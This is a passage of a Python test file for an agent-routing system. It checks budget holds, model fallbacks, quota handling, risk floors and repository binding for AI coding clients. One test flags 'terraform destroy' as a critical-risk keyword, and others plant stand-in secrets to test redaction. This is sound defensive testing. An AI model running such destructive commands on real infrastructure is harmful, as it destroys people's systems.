    trusted = here.directory / TRUSTED_POLICY_FILE
    document = yaml.safe_load(trusted.read_text(encoding="utf-8"))
    document["version"] = "99"
    _yaml(trusted, document)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    identity = here.ledger.identity(submitted.run_id)
    assert identity.config_versions.trusted_policy.startswith("99")


def test_the_runner_takes_each_end_once_whenever_it_comes() -> None:
    from concurrent.futures import Future

    from agent_router.ledger import executor as executing

    runner = object.__new__(executing._Runner)
    first: Future[Any] = Future()
    second: Future[Any] = Future()
    runner._started = [first, second]
    first.set_result("first")

    def waited(futures: Any, **_: Any) -> Any:
        # The second ends after the set of ends was read.
        second.set_result("second")
        return {first}, {second}

    original = executing.concurrent.futures.wait
    executing.concurrent.futures.wait = waited  # type: ignore[assignment]
    try:
        assert runner.wait() == ["first"]
    finally:
        executing.concurrent.futures.wait = original
    assert runner._started == [second]
    assert runner.wait() == ["second"]
    assert runner.wait() == []


class _Raising:
    """Claude Code, except that a question of one node fails in the router's own code."""

    name = "claude-code"

    def __init__(self, node: str) -> None:
        self._node = node
        self._real = ClaudeCode()

    def capabilities(self) -> Any:
        return self._real.capabilities()

    def ready(self, seat: Any, scratch: Path) -> Any:
        return self._real.ready(seat, scratch)

    def execute(self, seat: Any, task: Any, **options: Any) -> Any:
        if task.run.node == self._node:
            raise OSError("the adapter's pipe broke")
        return self._real.execute(seat, task, **options)


def test_a_question_that_fails_after_its_launch_is_uncertain_and_the_run_ends(
    tmp_path: Path,
) -> None:
    here = machine(tmp_path, adapters={"claude-code": lambda: _Raising("classify")})
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    asked = [one for one in result.agent_runs if one.node == "classify"]
    assert asked and {one.state for one in asked} == {"uncertain"}
    # Without the classifier's claim the risk is high; the run ends, its budget too.
    assert result.risk is not None and result.risk.effective.risk == "high"
    account = here.budgets.account(submitted.run_id)
    assert account.ended is not None and not account.running
    assert all(hold.launched for hold in account.holds)


def test_a_question_held_before_is_never_asked_again(tmp_path: Path) -> None:
    here = machine(tmp_path)
    reserve, settle = here.budgets.reserve, here.budgets.settle

    def replayed(run_id: str, agent_run: Any, *arguments: Any, **options: Any) -> Any:
        held = reserve(run_id, agent_run, *arguments, **options)
        if agent_run.node != "classify":
            return held
        # As if an earlier attempt of the same name had been held, and had ended since.
        ended = agent_run.model_copy(
            update={
                "state": "cancelled",
                "error": NormalizedError(code="cancelled", message="earlier", retryable=False),
                "finished_at": datetime.now(UTC),
            }
        )
        settle(run_id, ended, datetime.now(UTC))
        return type(held)(held.hold, "replay")

    here.budgets.reserve = replayed  # type: ignore[method-assign]
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status in ("completed", "blocked")
    asked = [seen for seen in clients.seen(here.program) if "claude-haiku-5-5" in seen["arguments"]]
    assert not [seen for seen in asked if "--print" in seen["arguments"]]


def test_work_on_the_run_branch_is_handed_over_when_a_later_step_fails(tmp_path: Path) -> None:
    here = machine(
        tmp_path,
        writes={},
        plan=_plan(
            _writer("first", "FIRST: replace 'teh' in docs/a.md."),
            _writer("second", "SECOND: polish docs/a.md.", after=("first",)),
        ),
        writes_if=[
            {"seen": "FIRST:", "writes": {"docs/a.md": "Alpha has a typo: the.\n"}},
            {"seen": "SECOND:", "exit": 3},
        ],
    )
    submitted = here.served.submit(here.request("Fix docs/a.md, then look at docs/b.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked", result.error
    assert {one.node: one.state for one in result.agent_runs}["first"] == "succeeded"
    assert result.patch is not None and result.gate is None
    head = result.patch.subject.head_revision
    branch = f"refs/heads/autoroute/{submitted.run_id}"
    assert _git(here.repository, "rev-parse", branch) == head
    assert _git(
        here.repository, "diff", "--name-only", result.patch.subject.base_revision, head
    ) == ("docs/a.md")
    [kept] = here.ledger.artifacts(submitted.run_id)
    assert kept.digest == result.patch.subject.diff_digest


def test_work_that_undoes_itself_changed_nothing(tmp_path: Path) -> None:
    here = machine(
        tmp_path,
        writes={},
        plan=_plan(
            _writer("first", "FIRST: replace 'teh' in docs/a.md."),
            _writer("second", "SECOND: put docs/a.md back.", after=("first",)),
        ),
        writes_if=[
            {"seen": "FIRST:", "writes": {"docs/a.md": "Alpha has a typo: the.\n"}},
            {"seen": "SECOND:", "writes": {"docs/a.md": "Alpha has a typo: teh.\n"}},
        ],
    )
    submitted = here.served.submit(here.request("Fix docs/a.md, then look at docs/b.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert [one.state for one in result.agent_runs if one.workspace.writable] == [
        "succeeded",
        "succeeded",
    ]
    assert result.status == "blocked" and result.patch is None
    assert [blocker.code for blocker in result.blockers] == ["no_change"]


def test_what_an_investigator_found_is_given_to_the_step_that_depends_on_it(
    tmp_path: Path,
) -> None:
    look = {
        "id": "look",
        "role": "investigator",
        "title": "Find the magic word",
        "instructions": "LOOK: find the word the writer needs.",
        "write_scope": [],
        "capabilities": ["read-repo"],
    }
    here = machine(
        tmp_path,
        writes={},
        plan=_plan(look, _writer("write", "WRITE: put the word in docs/a.md.", after=("look",))),
        says_if=[{"seen": "LOOK:", "says": "The magic word is PLUGH. password=hunter2hunter2"}],
        writes_if=[{"seen": "PLUGH", "writes": {"docs/a.md": "PLUGH\n"}}],
    )
    submitted = here.served.submit(here.request("Put the word in docs/a.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.patch is not None, (result.status, result.blockers, result.error)
    [write] = [
        seen["input"]
        for seen in clients.seen(here.program)
        if seen["input"] and "WRITE:" in seen["input"]
    ]
    assert "The magic word is PLUGH." in write and "hunter2hunter2" not in write


def test_a_reviewer_is_shown_the_change_made_safe_and_whole_or_not_at_all(
    here: Machine,
) -> None:
    from agent_router.contracts.plan import PlanNode
    from agent_router.intake import context as contexts
    from agent_router.ledger import executor as executing
    from agent_router.ledger.workspaces import Change, Workspaces

    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    identity = here.ledger.identity(submitted.run_id)
    pinned = here.configuration.restore(
        identity, GitDirectory.from_json(here.ledger.read_note(submitted.run_id, REPOSITORY_NOTE))
    )
    refreshed = here.configuration.refresh(pinned)
    assert refreshed is not None
    context = contexts.words_only(
        refreshed,
        identity,
        here.ledger.request(submitted.run_id),
        use_mode=executing.use_mode_of(identity),
        clock=lambda: datetime.now(UTC),
    )
    directory = here.state / "runs" / submitted.run_id
    directory.mkdir(parents=True, exist_ok=True)
    spaces = Workspaces(
        here.repository, directory, submitted.run_id, identity.workspace.base_revision
    )
    spaces.open()

    def changed(text: str, name: str) -> str:
        lease = spaces.worktree(name, spaces.base)
        (lease.path / "docs" / "a.md").write_text(text)
        change = spaces.collect(lease, ["docs/**"])
        assert isinstance(change, Change)
        return change.commit

    runner = object.__new__(executing._Runner)
    runner._executor = here.executor
    runner._run = executing._Run(
        identity,
        here.ledger.request(submitted.run_id),
        pinned,
        executing.use_mode_of(identity),
        directory,
        threading.Event(),
        context,
    )
    runner._spaces = spaces
    runner._found = {}
    review = PlanNode.parse(
        {
            "id": "review",
            "role": "reviewer",
            "title": "Review the change",
            "instructions": "Read the change.",
            "write_scope": [],
        }
    )
    # A reviewer of the plan's own, not a review the gate demands: it reads and reports.
    runner._schedule = SimpleNamespace(  # type: ignore[assignment]
        nodes={
            "review": SimpleNamespace(
                plan=review, round=1, asked=[], fixing=False, bound=None, ends=[], opened=0
            )
        },
        reviews={},
    )
    shown = runner._prompt(refreshed, review, changed("api_key = sk-live-abcdefghijklmnop\n", "a1"))
    assert isinstance(shown, executing._Prompt) and shown.review is None
    assert "abcdefghijklmnop" not in shown.text and "[redacted]" in shown.text
    whole = "".join(f"Line {number} of an ordinary document.\n" for number in range(40_000))
    refused = runner._prompt(refreshed, review, changed(whole, "a2"))
    assert isinstance(refused, NormalizedError) and "not reviewed in part" in refused.message


def test_a_floor_the_first_writer_s_work_meets_holds_the_next_one(tmp_path: Path) -> None:
    here = machine(
        tmp_path,
        writes={},
        plan=_plan(
            _writer("first", "FIRST: replace 'teh' in docs/a.md."),
            {
                **_writer("second", "SECOND: polish docs/b.md.", after=("first",)),
                "write_scope": ["docs/b.md"],
            },
        ),
        writes_if=[
            {"seen": "FIRST:", "writes": {"docs/a.md": "Alpha uses terraform destroy.\n"}},
            {"seen": "SECOND:", "writes": {"docs/b.md": "Beta.\n"}},
        ],
        risk_floors=[
            {
                "id": "destroys",
                "min_risk": "critical",
                "reason": "Says it destroys",
                "keywords": ["terraform destroy"],
            }
        ],
    )
    submitted = here.served.submit(here.request("Fix docs/a.md and docs/b.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    # The second writer is decided at the risk the first one's work reached: nobody may
    # implement at critical risk, so it is not dispatched.
    assert "second" not in _nodes(result), _nodes(result)
    assert result.status == "blocked" and result.patch is not None
    assert result.risk is not None and result.risk.effective.risk == "critical"


# --- review round 2 ----------------------------------------------------------------------------


def _ended(here: Machine, run_id: str) -> None:
    """The run ended, every dispatch with an end, its account too."""
    assert here.served.status(run_id).state in ("completed", "blocked", "failed", "cancelled")
    result = here.served.result(run_id)
    assert all(one.state not in ("queued", "running") for one in result.agent_runs)
    account = here.budgets.account(run_id)
    assert account.ended is not None and not account.running


def test_a_question_whose_launch_is_not_written_is_never_asked_and_the_run_ends(
    tmp_path: Path,
) -> None:
    here = machine(tmp_path)
    launch = here.budgets.launch
    refused: list[str] = []

    def failing(run_id: str, agent_run_id: str, now: datetime) -> Any:
        if agent_run_id == attempt_id(run_id, "classify", 1):
            refused.append(agent_run_id)
            raise OSError("disk I/O error")
        return launch(run_id, agent_run_id, now)

    here.budgets.launch = failing  # type: ignore[method-assign]
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    assert refused
    _ended(here, submitted.run_id)
    result = here.served.result(submitted.run_id)
    [asked] = [one for one in result.agent_runs if one.node == "classify"]
    # Never launched: given back, and the client never asked.
    assert asked.state == "cancelled"
    hold = here.budgets.account(submitted.run_id).hold(asked.agent_run_id)
    assert hold is not None and not hold.launched and hold.counted_usd == 0
    assert not [
        seen
        for seen in clients.seen(here.program)
        if "claude-haiku-5-5" in seen["arguments"] and "--print" in seen["arguments"]
    ]


def test_a_question_left_open_before_is_closed_and_not_asked(tmp_path: Path) -> None:
    here = machine(tmp_path)
    reserve = here.budgets.reserve

    def replayed(run_id: str, agent_run: Any, *arguments: Any, **options: Any) -> Any:
        held = reserve(run_id, agent_run, *arguments, **options)
        # As if an earlier attempt of the same name had been held and never ended.
        return held if agent_run.node != "classify" else type(held)(held.hold, "replay")

    here.budgets.reserve = replayed  # type: ignore[method-assign]
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    _ended(here, submitted.run_id)
    assert not [
        seen
        for seen in clients.seen(here.program)
        if "claude-haiku-5-5" in seen["arguments"] and "--print" in seen["arguments"]
    ]


def test_a_run_whose_end_cannot_be_written_is_recovered_not_left_running(
    tmp_path: Path,
) -> None:
    from agent_router.contracts.lifecycle import LedgerError

    here = machine(tmp_path)

    def refusing(*_: Any, **__: Any) -> Any:
        raise LedgerError(ErrorCode.INTERNAL, "the disk is full")

    here.ledger.finish = refusing  # type: ignore[method-assign]
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "failed" and result.error is not None
    assert result.error.code == "interrupted"
    assert all(one.state not in ("queued", "running") for one in result.agent_runs)


def test_a_plan_is_not_offered_under_terms_changed_while_it_was_made(tmp_path: Path) -> None:
    here = machine(
        tmp_path,
        plan=_plan(
            _writer("first", "FIRST: fix docs/a.md."),
            {**_writer("second", "SECOND: fix docs/b.md."), "write_scope": ["docs/b.md"]},
        ),
    )
    settle = here.budgets.settle
    trusted = here.directory / TRUSTED_POLICY_FILE

    def settled(run_id: str, agent_run: Any, now: datetime, **options: Any) -> Any:
        account = settle(run_id, agent_run, now, **options)
        if agent_run.node == "plan":
            # A valid new trusted policy that asks for review from low risk on.
            document = yaml.safe_load(trusted.read_text(encoding="utf-8"))
            document["version"] = "99"
            document["review_from"] = "low"
            _yaml(trusted, document)
        return account

    here.budgets.settle = settled  # type: ignore[method-assign]
    submitted = here.served.submit(
        here.request("Fix docs/a.md, then look at docs/b.md.", mode="plan")
    )
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert "plan" in _nodes(result)
    assert result.status == "blocked", result.blockers
    assert "stale_evidence" in [blocker.code for blocker in result.blockers]


def _metered(models: dict[str, Any]) -> None:
    for model in models["models"]:
        if model["id"] == "claude-sonnet":
            model["auth"] = {"mode": "api_key", "credential": "env:AGENT_ROUTER_TEST_KEY"}
            model["cost"] = {
                "kind": "metered",
                "input_usd_per_mtok": "3.00",
                "output_usd_per_mtok": "15.00",
            }


def test_a_paid_model_whose_client_cannot_be_held_to_it_is_never_launched(
    tmp_path: Path,
) -> None:
    here = machine(tmp_path, registry=_metered)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md.", budget="3.00"))
    here.run(submitted.run_id)
    _ended(here, submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked", (result.error, result.blockers)
    # Known before it is chosen (ADR 0021): no step is routed to it, nothing is held for it.
    assert [b.code for b in result.blockers] == ["no_eligible_model"], result.blockers
    assert "cannot be launched or held here: claude-sonnet" in result.blockers[0].message
    assert not [one for one in result.agent_runs if one.node == "implement"]
    assert not [
        seen
        for seen in clients.seen(here.program)
        if "claude-sonnet-5-5" in seen["arguments"] and "--print" in seen["arguments"]
    ]


# --- the caller's manufacturer (ADR 0021) ------------------------------------------------------

#: Codex out of quota, whatever it is asked.
SPENT = {
    "out": [
        clients.CODEX_STARTED,
        clients.CODEX_TURN,
        {"type": "turn.failed", "error": {"message": "You've hit your usage limit. Try later."}},
    ],
    "exit": 1,
}


def _codex_asked_too(*roles: str) -> Callable[[dict[str, Any]], None]:
    """Codex qualified for the router's own questions as well, Haiku its classifier fallback."""

    def changed(models: dict[str, Any]) -> None:
        for model in models["models"]:
            if model["id"] == "gpt-codex":
                first = model["qualifications"][0]
                model["qualifications"] += [
                    {**first, "role": role, "max_risk": "critical"} for role in roles
                ]
                model["fallback"] = ["claude-haiku", "claude-sonnet"]

    return changed


def _reserved(
    here: Machine, result: Any
) -> list[tuple[str, str, str, str | None, tuple[str, ...]]]:
    """Every dispatch of the run as the usage log holds it: its node, model, decision, what
    it took over from, and why it was chosen."""
    nodes = {one.agent_run_id: one.node for one in result.agent_runs}
    return [
        (
            nodes[line.event.dispatch.agent_run_id],
            line.event.dispatch.model,
            line.event.decision,
            line.event.replaces,
            line.event.reasons,
        )
        for line in SqliteUsageStore(here.state / USAGE_FILE).events(
            Scope("acme"), run_id=result.run_id
        )
        if line.event.kind == "dispatch_reserved"
    ]


def _runs(program: Path) -> int:
    """How many tasks a client was started for."""
    return sum(1 for seen in clients.seen(program) if seen["arguments"][:2] == ["exec", "--json"])


README_PLAN = _plan(
    {
        "id": "fix-readme",
        "role": "implementer",
        "title": "Fix the typo in docs/README.md",
        "instructions": "Replace 'teh' with 'the' in docs/README.md.",
        "write_scope": ["docs/README.md"],
        "capabilities": ["edit-files"],
    }
)


def test_a_model_the_run_saw_run_out_is_not_chosen_again_by_any_of_its_steps(
    tmp_path: Path,
) -> None:
    here = machine(
        tmp_path,
        writes={"docs/README.md": "The monitoring role checks the disks.\n"},
        plan=README_PLAN,
        codex=SPENT,
        registry=_codex_asked_too("classifier", "planner"),
    )
    submitted = here.served.submit(here.request("Fix the typo in the docs.", client="codex"))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    # Out of quota on the classifier's question: its registered fallback answers, and the
    # planner, the writer and the final diff's classifier pass Codex over. Codex ran once.
    assert _runs(tmp_path / "codex-bin" / "codex") == 1
    unavailable = ("only_qualified", "data_eligibility", "caller_manufacturer_unavailable")
    assert _reserved(here, result) == [
        (
            "classify",
            "gpt-codex",
            "initial",
            None,
            ("only_qualified", "data_eligibility", "caller_manufacturer"),
        ),
        (
            "classify",
            "claude-haiku",
            "fallback",
            "gpt-codex",
            (
                "only_qualified",
                "data_eligibility",
                "fallback_quota_exhausted",
                "caller_manufacturer_unavailable",
            ),
        ),
        ("plan", "claude-sonnet", "initial", None, unavailable),
        ("fix-readme", "claude-sonnet", "initial", None, unavailable),
        ("reassess", "claude-haiku", "initial", None, unavailable),
    ]
    [failed] = [one for one in result.agent_runs if one.model.registry_id == "gpt-codex"]
    assert failed.error is not None and failed.error.code == "quota_exhausted"


def test_a_model_the_work_saw_run_out_does_not_assess_the_work(tmp_path: Path) -> None:
    claimed = [
        clients.CODEX_STARTED,
        clients.CODEX_TURN,
        clients.codex_item("agent_message", text=json.dumps({**CLAIM, "model": "gpt-codex"})),
        clients.codex_done(),
    ]
    here = machine(
        tmp_path,
        # Codex answers its questions, and is out of quota for the work.
        codex={"out": claimed, "out_if": [{"seen": "You may change only files", **SPENT}]},
        registry=_codex_asked_too("classifier"),
    )
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md.", client="codex"))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    assert [(one.node, one.model.registry_id, one.state) for one in result.agent_runs] == [
        ("classify", "gpt-codex", "succeeded"),
        ("implement", "gpt-codex", "failed"),
        ("implement", "claude-sonnet", "succeeded"),
        # What the work saw run out is not asked about the work.
        ("reassess", "claude-haiku", "succeeded"),
    ]


def _codex_paid(models: dict[str, Any]) -> None:
    """Codex through an API key, paid by use: its client cannot be held to a dispatch's limits."""
    _codex_asked_too("classifier")(models)
    for model in models["models"]:
        if model["id"] == "gpt-codex":
            model["auth"] = {"mode": "api_key", "credential": "env:AGENT_ROUTER_TEST_KEY"}
            model["cost"] = {
                "kind": "metered",
                "input_usd_per_mtok": "1.25",
                "output_usd_per_mtok": "10.00",
            }


def test_a_caller_s_model_that_cannot_be_launched_here_is_passed_over_by_every_step(
    tmp_path: Path,
) -> None:
    here = machine(tmp_path, codex={}, registry=_codex_paid)
    submitted = here.served.submit(
        here.request("Fix the typo in docs/README.md.", budget="3.00", client="codex")
    )
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    # Codex is the caller's, and paid by use through a client that cannot be held to what
    # the budget holds: no step chooses it, and the run is done on what may be launched.
    assert result.status == "completed", (result.blockers, result.error)
    assert _runs(tmp_path / "codex-bin" / "codex") == 0
    assert [(node, model) for node, model, *_ in _reserved(here, result)] == [
        ("classify", "claude-haiku"),
        ("implement", "claude-sonnet"),
        ("reassess", "claude-haiku"),
    ]


class _HeldCodex(Codex):
    """Codex as if it could be held to a dispatch's token limits: a paid Codex may be held."""

    def capabilities(self) -> Any:
        return replace(super().capabilities(), token_limits=True)


def _sonnet_classifies_too(models: dict[str, Any]) -> None:
    """Codex paid by use and asked first; Sonnet a classifier too, Haiku its fallback."""
    _codex_paid(models)
    for model in models["models"]:
        if model["id"] == "claude-sonnet":
            first = model["qualifications"][0]
            model["qualifications"].append({**first, "role": "classifier", "max_risk": "critical"})
            model["fallback"] = ["claude-haiku"]


def test_a_question_the_budget_refused_takes_no_attempt_number(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    # Ranked as if nothing were known of what the work needs (``Executor._purse``): the
    # caller's Codex is asked first, and the budget refuses it.
    monkeypatch.setattr(Executor, "_purse", lambda self, run, work: lambda configuration: None)
    here = machine(
        tmp_path,
        plan=README_PLAN,
        codex={},
        adapters={"codex": _HeldCodex},
        registry=_sonnet_classifies_too,
    )
    # Sonnet asked to classify fails.
    rules_file = here.program.with_name("claude.json")
    rules = json.loads(rules_file.read_text(encoding="utf-8"))
    for rule in rules:
        if rule.get("when") == ["--print", "dontAsk", "claude-sonnet-5-5"]:
            rule["out_if"] = [{"seen": "ModelRiskClaim", "out": ["overloaded"], "exit": 1}]
    rules_file.write_text(json.dumps(rules), encoding="utf-8")
    submitted = here.served.submit(
        here.request("Fix the typo in the docs.", budget="0.0001", client="codex")
    )
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    # Codex is the caller's and asked first; the budget has no place for it. Sonnet, asked
    # next, fails, and Haiku takes over from it: attempts 1 and 2, as if Codex had never been
    # chosen.
    asked = [
        (one.node, one.model.registry_id, one.attempt)
        for one in result.agent_runs
        if one.node == "classify"
    ]
    assert asked == [("classify", "claude-sonnet", 1), ("classify", "claude-haiku", 2)]
    [first, then] = [one for one in result.agent_runs if one.node == "classify"]
    assert then.fallback_of == first.agent_run_id
    refused = [
        line.event
        for line in SqliteUsageStore(here.state / USAGE_FILE).events(
            Scope("acme"), run_id=result.run_id
        )
        if line.event.kind == "dispatch_refused"
    ]
    # Each refusal is recorded under an identity no dispatch has.
    assert refused and {event.reason for event in refused} == {"ceiling"}
    dispatched = {one.agent_run_id for one in result.agent_runs}
    assert not {event.agent_run_id for event in refused} & dispatched
    assert _runs(tmp_path / "codex-bin" / "codex") == 0


def test_a_model_whose_client_is_not_bound_here_is_passed_over_subscription_or_not(
    tmp_path: Path,
) -> None:
    here = machine(tmp_path, codex={}, registry=_codex_asked_too("classifier"))
    # The Codex login is still bound, its client no longer.
    bindings = here.directory / BINDINGS_FILE
    document = yaml.safe_load(bindings.read_text(encoding="utf-8"))
    document["runtimes"] = [
        one for one in document["runtimes"] if one["runtime_adapter"] != "codex"
    ]
    _yaml(bindings, document)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md.", client="codex"))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "completed", (result.blockers, result.error)
    assert [(node, model) for node, model, *_ in _reserved(here, result)] == [
        ("classify", "claude-haiku"),
        ("implement", "claude-sonnet"),
        ("reassess", "claude-haiku"),
    ]


def test_a_model_found_unseated_when_it_is_asked_is_not_sent_the_question(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from agent_router.intake import classify

    # Ranked as if the Codex client were still bound; it is not when the question is sent.
    real = classify.classify

    def ranked_before(*arguments: Any, seen: Any = None, **options: Any) -> Any:
        def blind(terms: Any) -> Any:
            return replace(seen(terms), unlaunchable=frozenset())

        return real(*arguments, seen=blind if seen is not None else None, **options)

    monkeypatch.setattr(classify, "classify", ranked_before)
    here = machine(tmp_path, codex={}, registry=_codex_asked_too("classifier"))
    bindings = here.directory / BINDINGS_FILE
    document = yaml.safe_load(bindings.read_text(encoding="utf-8"))
    document["runtimes"] = [
        one for one in document["runtimes"] if one["runtime_adapter"] != "codex"
    ]
    _yaml(bindings, document)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md.", client="codex"))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    # Codex, chosen first, is seen unseated before anything is numbered or held: Haiku is
    # asked, as a first choice.
    assert result.status == "completed", (result.blockers, result.error)
    assert [(node, model) for node, model, *_ in _reserved(here, result)] == [
        ("classify", "claude-haiku"),
        ("implement", "claude-sonnet"),
        ("reassess", "claude-haiku"),
    ]
    [classified] = [one for one in result.agent_runs if one.node == "classify"]
    assert (classified.attempt, classified.fallback_of) == (1, None)


def test_planners_the_budget_has_no_money_for_block_the_run_on_the_budget(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setenv("AGENT_ROUTER_TEST_KEY", "stand-in-key-0123456789")

    def paid_planners(models: dict[str, Any]) -> None:
        _metered(models)
        _codex_paid(models)
        _codex_asked_too("planner")(models)

    here = machine(
        tmp_path,
        plan=README_PLAN,
        codex={},
        adapters={"codex": _HeldCodex, "claude-code": _HeldClaude},
        registry=paid_planners,
    )
    submitted = here.served.submit(
        here.request("Fix the typo in the docs.", budget="0.001", client="codex")
    )
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    # Haiku classifies for nothing; both planners are paid and refused on the ceiling, one after
    # the other. The budget, not the models, is why no plan was made.
    assert [one.node for one in result.agent_runs] == ["classify"]
    assert result.status == "blocked"
    assert [blocker.code for blocker in result.blockers] == ["budget_exhausted"]
    assert "ceiling" in result.blockers[0].message


def _paid_haiku_free_codex(models: dict[str, Any]) -> None:
    """Sonnet the one writer, paid by use; Haiku paid too; Codex a free classifier."""
    _metered(models)
    _codex_asked_too("classifier")(models)
    for model in models["models"]:
        if model["id"] == "claude-haiku":
            model["auth"] = {"mode": "api_key", "credential": "env:AGENT_ROUTER_TEST_KEY"}
            model["cost"] = {
                "kind": "metered",
                "input_usd_per_mtok": "1.00",
                "output_usd_per_mtok": "5.00",
            }
        if model["id"] == "gpt-codex":
            model["qualifications"] = [
                each for each in model["qualifications"] if each["role"] != "implementer"
            ]


def test_the_caller_s_classifier_does_not_take_money_the_one_writer_needs(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setenv("AGENT_ROUTER_TEST_KEY", "stand-in-key-0123456789")
    claimed = [
        clients.CODEX_STARTED,
        clients.CODEX_TURN,
        clients.codex_item("agent_message", text=json.dumps({**CLAIM, "model": "gpt-codex"})),
        clients.codex_done(),
    ]
    found: dict[str, list[tuple[str, str]]] = {}
    for budget in ("3.00", "1.08"):
        here = machine(
            tmp_path / budget,
            codex={"out": claimed},
            adapters={"claude-code": _HeldClaude},
            registry=_paid_haiku_free_codex,
        )
        submitted = here.served.submit(
            here.request("Fix the typo in docs/README.md.", budget=budget, client="claude-code")
        )
        here.run(submitted.run_id)
        result = here.served.result(submitted.run_id)
        assert result.status == "completed", (budget, result.blockers, result.error)
        found[budget] = [(one.node, one.model.registry_id) for one in result.agent_runs]
    # With money to spare, the caller's Haiku classifies, and is charged for it. When Sonnet's
    # hold (1.08 USD) is all there is, a charge would leave the one writer none: the free
    # Codex classifies, and Sonnet does the work.
    assert found["3.00"][:2] == [("classify", "claude-haiku"), ("implement", "claude-sonnet")]
    assert found["1.08"][:2] == [("classify", "gpt-codex"), ("implement", "claude-sonnet")]


def test_a_run_with_no_dispatch_left_is_blocked_by_its_budget(tmp_path: Path) -> None:
    here = machine(tmp_path, plan=README_PLAN, codex={}, registry=_codex_asked_too("planner"))
    # The project allows one dispatch a run.
    policy = yaml.safe_load((here.repository / POLICY_FILE).read_text(encoding="utf-8"))
    policy["budget"]["max_agent_runs"] = 1
    _yaml(here.repository / POLICY_FILE, policy)
    _git(here.repository, "commit", "-q", "-am", "one dispatch")
    submitted = here.served.submit(here.request("Fix the typo in the docs.", client="codex"))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    # The classifier had the one dispatch; no planner can have another, whichever it is.
    assert [one.node for one in result.agent_runs] == ["classify"]
    assert result.status == "blocked"
    assert [blocker.code for blocker in result.blockers] == ["budget_exhausted"]


def test_a_patch_whose_branch_cannot_be_made_is_handed_over_all_the_same(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    from agent_router.ledger import workspaces

    def refused(*_: Any) -> str:
        raise PermissionError(13, "Permission denied")

    monkeypatch.setattr(workspaces.Workspaces, "publish", refused)
    here = machine(tmp_path)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked" and result.patch is not None
    assert [blocker.code for blocker in result.blockers] == ["router_error"]
    assert "not in the repository" in result.blockers[0].message
    [kept] = here.ledger.artifacts(submitted.run_id)
    assert kept.digest == result.patch.subject.diff_digest


def test_commits_go_to_no_repository_that_is_no_longer_bound_when_they_would(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """The destination is bound again right before the commits are given to it."""
    from agent_router.ledger import workspaces

    contains_base = workspaces.Workspaces.contains_base
    elsewhere = tmp_path / "elsewhere"
    elsewhere.mkdir()

    def unbound_now(self: Any) -> bool:
        bindings = yaml.safe_load((here.directory / BINDINGS_FILE).read_text())
        bindings["projects"][0]["workspaces"][0]["path"] = str(elsewhere)
        _yaml(here.directory / BINDINGS_FILE, bindings)
        return contains_base(self)

    here = machine(tmp_path)
    monkeypatch.setattr(workspaces.Workspaces, "contains_base", unbound_now)
    submitted = here.served.submit(here.request("Fix the typo in docs/README.md."))
    here.run(submitted.run_id)
    result = here.served.result(submitted.run_id)
    assert result.status == "blocked" and result.patch is not None
    assert any("no longer bound" in one.message for one in result.blockers), result.blockers
    branches = _git(here.repository, "branch", "--list", "autoroute/*")
    assert branches.strip() == ""


def _swapped(here: Machine, tmp_path: Path) -> Path:
    """Put another repository under the name of the person's: where the original went."""
    elsewhere = tmp_path / "elsewhere"
    elsewhere.mkdir(exist_ok=True)
    _git(elsewhere, "init", "-q", "-b", "master")
    aside = tmp_path / "aside.git"
    (here.repository / ".git").rename(aside)
    (elsewhere / ".git").rename(here.repository / ".git")
    return aside


def _refs(git_dir: Path) -> str:
    return subprocess.run(
        ["git", "--git-dir", str(git_dir), "for-each-ref", "--format=%(refname)"],
        capture_output=True,
        text=True,
        check=True,
    ).stdout


def _loose_objects(git_dir: Path) -> int:
    return sum(1 for one in (git_dir / "objects").glob("??/*"))


def test_commits_go_only_to_the_repository_the_run_was_accepted_for(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Another directory under the same name once the patch is formed: refresh says no."""
    from agent_router.ledger import workspaces
    from agent_router.ledger.executor import HANDOVER_PATCH

    note = SqliteLedger.note
    here: Machine | None = None

    def swapped_after(self: Any, run_id: str, name: str, body: str) -> None:
        note(self, run_id, name, body)
        if name == HANDOVER_PATCH:
            assert here is not None
            _swapped(here, tmp_path)

